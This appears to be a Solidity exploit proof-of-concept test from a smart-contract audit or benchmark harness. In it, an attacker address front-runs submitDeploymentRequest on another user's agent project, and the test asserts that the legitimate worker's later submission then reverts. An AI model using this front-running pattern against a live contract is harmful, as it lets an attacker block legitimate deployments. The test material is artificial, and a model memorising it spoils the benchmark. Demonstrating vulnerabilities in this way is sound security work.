// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    bytes32 p1;
    bytes32 p2;
    bytes32 r1;
    bytes32 r2;
    address user;
    address attacker;
    address worker;

    function exploit() internal override {
        user = vm.addr(0xB0B);
        attacker = vm.addr(0xBAD);
        worker = workerAddress;

        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();
        _probeBefore();
        _attack();
        _probeAfter();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        p1 = keccak256("project-one");
        p2 = keccak256("project-two");

        vm.prank(user);
        r1 = blueprint.createAgentWithToken(p1, "proposal-one", address(0), "server", address(mockToken));
        vm.prank(user);
        r2 = blueprint.createAgentWithToken(p2, "proposal-two", address(0), "server", address(mockToken));
    }

    function _probeBefore() private {
        vm.prank(worker);
        bool ok = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, p1, r1)
        );
        assertTrue(ok, "legitimate worker submit before attack failed");
    }

    function _attack() private {
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, r2);
    }

    function _probeAfter() private {
        vm.prank(worker);
        bool ok = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, p2, r2)
        );
        assertFalse(ok, "legitimate worker submit after attack should revert");
    }
}
